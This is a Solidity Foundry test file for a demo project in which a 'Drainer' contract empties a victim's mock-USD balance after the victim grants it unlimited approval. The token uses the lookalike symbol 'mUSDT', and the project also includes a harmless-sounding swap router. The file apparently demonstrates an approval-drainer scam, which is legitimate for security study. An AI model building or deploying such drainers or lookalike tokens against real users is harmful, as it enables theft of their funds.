// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {MockUSD} from "../src/MockUSD.sol";
import {SafeSwapRouter} from "../src/SafeSwapRouter.sol";
import {Drainer} from "../src/Drainer.sol";

contract DemoTest is Test {
    MockUSD token;
    SafeSwapRouter router;
    Drainer drainer;
    address deployer = makeAddr("deployer");
    address victim = makeAddr("victim");

    function setUp() public {
        vm.startPrank(deployer);
        token = new MockUSD(deployer);
        router = new SafeSwapRouter();
        drainer = new Drainer(deployer);
        token.mint(victim, 850e6);
        vm.stopPrank();
    }

    function test_TokenMetadata() public view {
        assertEq(token.name(), "Mock USD");
        assertEq(token.symbol(), "mUSDT");
        assertEq(token.decimals(), 6);
        assertEq(token.balanceOf(victim), 850e6);
    }

    function test_OnlyOwnerCanMint() public {
        vm.prank(victim);
        vm.expectRevert();
        token.mint(victim, 1);
    }

    function test_DrainAfterUnlimitedApprove() public {
        vm.prank(victim);
        token.approve(address(drainer), type(uint256).max);
        vm.prank(deployer);
        uint256 taken = drainer.drainAll(address(token), victim);
        assertEq(taken, 850e6);
        assertEq(token.balanceOf(victim), 0);
        assertEq(token.balanceOf(deployer), 850e6);
    }

    function test_DrainFailsWithoutApproval() public {
        vm.prank(deployer);
        vm.expectRevert(bytes("nothing approved"));
        drainer.drainAll(address(token), victim);
    }

    function test_OnlyAttackerCanDrain() public {
        vm.prank(victim);
        token.approve(address(drainer), type(uint256).max);
        vm.prank(victim);
        vm.expectRevert(bytes("not attacker"));
        drainer.drainAll(address(token), victim);
    }

    function test_SafeSwapDepositWithdraw() public {
        vm.startPrank(victim);
        token.approve(address(router), 100e6);
        router.deposit(address(token), 100e6);
        assertEq(token.balanceOf(victim), 750e6);
        router.withdraw(address(token), 100e6);
        assertEq(token.balanceOf(victim), 850e6);
        vm.stopPrank();
    }
}
